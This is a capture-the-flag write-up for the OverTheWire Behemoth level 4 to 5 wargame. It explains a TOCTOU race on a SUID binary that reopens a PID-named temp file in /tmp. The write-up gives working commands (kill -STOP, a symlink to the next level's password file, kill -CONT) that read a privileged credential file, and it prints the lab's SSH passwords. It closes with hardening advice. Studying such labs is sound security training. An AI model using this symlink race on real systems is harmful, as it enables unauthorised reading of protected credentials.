---
title: "OverTheWire Behemoth — Level 4 → 5"
description: "A full step-by-step detailed write-up for OverTheWire Behemoth Level 4 → 5."
pubDate: "2024-09-17"
slug: "overTheWire-Behemoth-Level-4-to-5"
category: "Pwn"
series: "behemoth"
seriesOrder: 5
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "race-condition", "suid", "ltrace-strace", "ssh"]
officialUrl: "https://overthewire.org/wargames/behemoth/behemoth5.html"
comments: true
readingTime: 5
---

## Login

Log in as **behemoth4** using the password you obtained from Level 3 → 4.

```bash
ssh behemoth4@behemoth.labs.overthewire.org -p 2221
# password: ietheishei
```

---

## Task

The binary **`/behemoth/behemoth4`** creates a temporary file named after its own **PID** in `/tmp/`, then re-opens it.
If that file doesn’t exist, the program fails.
We can exploit this with a **race condition**: pause the program, replace `/tmp/<pid>` with a symlink to the password file, then let it continue.

---

## A little bit of Theory

This level demonstrates a **TOCTOU (Time-of-Check to Time-of-Use)** race condition (CWE-362 / CWE-377) on a shared directory. Rather than holding an open file descriptor or using an unpredictable random filename, `/behemoth/behemoth4` constructs a deterministic path from its **PID** (`/tmp/<pid>`), creates and closes it, and then reopens the same pathname from `/tmp`.

Because `/tmp` is world-writable and the Linux VFS resolves pathnames from scratch on every `open()` syscall, swapping `/tmp/<pid>` between `close()` and the second `open()` redirects which underlying inode the SUID binary reads:

```text
behemoth4 (euid=behemoth5)              Caller shell (behemoth4)
──────────────────────────              ────────────────────────
1. open("/tmp/<pid>", O_CREAT|O_WRONLY)
2. close(fd)
3. [delay / sleep window]  ◄──────────  kill -STOP $PID
                                        replace /tmp/<pid> with
                                        symlink -> /etc/behemoth_pass/behemoth5
                           ◄──────────  kill -CONT $PID
4. open("/tmp/<pid>", O_RDONLY)
   └─► VFS resolves symlink using euid=behemoth5, prints contents
```

Key OS primitives involved:

* **Process IDs and background jobs (`$!`):** Running a program with `&` starts it asynchronously, and bash stores the child's PID in `$!`—matching the filename `/behemoth/behemoth4` generates via `getpid()`.
* **POSIX job-control signals (`SIGSTOP` / `SIGCONT`):** Under Linux signal permissions (`kill(2)`), a caller can signal a child process whose real or saved user ID matches the caller's real or effective UID. Because your shell spawned `/behemoth/behemoth4`, its `ruid` is `behemoth4`, so `kill -STOP $PID` freezes execution in kernel space and widens the race window until `kill -CONT $PID` resumes it.
* **VFS symlink traversal:** Calling `open()` without `O_NOFOLLOW` causes the kernel to follow symbolic links transparently using the process's **effective UID (`behemoth5`)**.

### Static clues before tracing (`strings` & `objdump`)

Before running `strace`, `strings /behemoth/behemoth4` reveals the `/tmp/%d` path template, and `objdump -d -M intel /behemoth/behemoth4` (or `nm -u`) shows calls to `getpid`, `fopen`/`open`, `sleep`, and `putchar`/`puts`, confirming the order of operations and the built-in delay between closing and reopening the file. Note also the difference between dynamic tracers on SUID binaries: `strace` traces kernel syscalls (`open`, `close`, `nanosleep`, `read`) cleanly under your normal user privileges (dropping SUID elevation on `execve`), whereas `ltrace` tracks userspace library calls and likewise cannot elevate SUID privileges without root.







---

## Solution

### 1. Run the binary normally

```bash
cd /behemoth
./behemoth4
```

It exits immediately with no output. Suspicious.
Let’s trace syscalls:

```bash
strace ./behemoth4
```

Key lines:

```
open("/tmp/18680", O_WRONLY|O_CREAT|O_TRUNC, 0600) = 3
close(3)
open("/tmp/18680", O_RDONLY) = -1 ENOENT (No such file or directory)
```

**Explanation:** The program:

1. Creates `/tmp/<pid>`
2. Closes it
3. Immediately re-opens it → file missing!
   That’s our race condition.

---

### 2. Run in background to capture PID

```bash
/behemoth/behemoth4 &
PID=$!
```

* `&` → run program in background.
* `$!` → stores PID of last background command.

Check:

```bash
echo $PID
# e.g. 19283
```

---

### 3. Pause the process

```bash
kill -STOP $PID
```

Program is now frozen right after creating `/tmp/$PID`.

---

### 4. Create symlink

Replace the expected temp file with a symlink to the real password file:

```bash
ln -s /etc/behemoth_pass/behemoth5 /tmp/$PID
```

Now `/tmp/19283` actually points to `/etc/behemoth_pass/behemoth5`.

---

### 5. Resume process

```bash
kill -CONT $PID
```

When the program continues, it opens `/tmp/$PID` again. Because it’s now a symlink, it reveals the next password:

```
aizeeshing
```

---

## Password

```
aizeeshing
```

---

## Troubleshooting

* **Process ends too fast** → Pause immediately (`kill -STOP $PID` right after `&`, or chain `/behemoth/behemoth4 & PID=$!; kill -STOP $PID`). If the binary already exited before `kill -STOP` ran, `$PID` is no longer active.
* **`ln: failed to create symbolic link`: File exists** → If the binary created `/tmp/$PID` before pausing, remove the regular file (`rm -f /tmp/$PID`) or use `ln -sf /etc/behemoth_pass/behemoth5 /tmp/$PID` (check `ls -la /tmp/$PID` to confirm ownership under `/tmp`'s sticky bit `1777`).
* **Wrong symlink** → Verify `$PID` matches the filename in `/tmp` and that `/tmp/$PID` resolves to `/etc/behemoth_pass/behemoth5`.
* **Permission denied** → Only create the symlink inside `/tmp`, and remember that running under `strace` drops SUID elevation on `execve`.
* **Didn’t print password** → Retry; race conditions are timing-sensitive, and if `kill -STOP` arrives *after* the second `open()` failed, nothing will print after `kill -CONT`.

---

## Hardening note: Eliminating TOCTOU and `/tmp` symlink hazards

Temporary-file races are prevented at both the **application** and **kernel** layers on modern Linux distributions:

1. **Never reopen a temporary file by pathname in a shared directory:** Use `mkstemp()` (which sets `O_CREAT | O_EXCL` with randomized characters instead of a predictable PID) or Linux's `O_TMPFILE` flag (which creates an anonymous unlinked inode). Better still, keep the original file descriptor open and rewind it with `lseek(fd, 0, SEEK_SET)` instead of closing and reopening by path.
2. **Guard `open()` with `O_NOFOLLOW` and `fstat()`:** `O_NOFOLLOW` causes `open()` to fail with `ELOOP` if the target is a symbolic link, and `fstat(fd, &st)` verifies that the opened descriptor refers to a regular file owned by the expected UID.
3. **Kernel `sysctl` protections (`fs.protected_symlinks=1`):** Modern Linux kernels enable `fs.protected_symlinks=1` and `fs.protected_regular` by default. Inside world-writable sticky directories like `/tmp` (`1777`), `fs.protected_symlinks=1` refuses to follow a symlink unless the symlink's owner matches the follower's `fsuid` or the directory owner—blocking cross-user `/tmp` symlink tricks even in legacy code.

---

## Copy-paste quick run

```bash
ssh behemoth4@behemoth.labs.overthewire.org -p 2221

/behemoth/behemoth4 &
PID=$!
kill -STOP $PID
ln -s /etc/behemoth_pass/behemoth5 /tmp/$PID
kill -CONT $PID
```

---

**Congrats 🎉** You exploited a race condition with PID-based temp files and used a symlink to read the next password. Welcome to **behemoth5**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
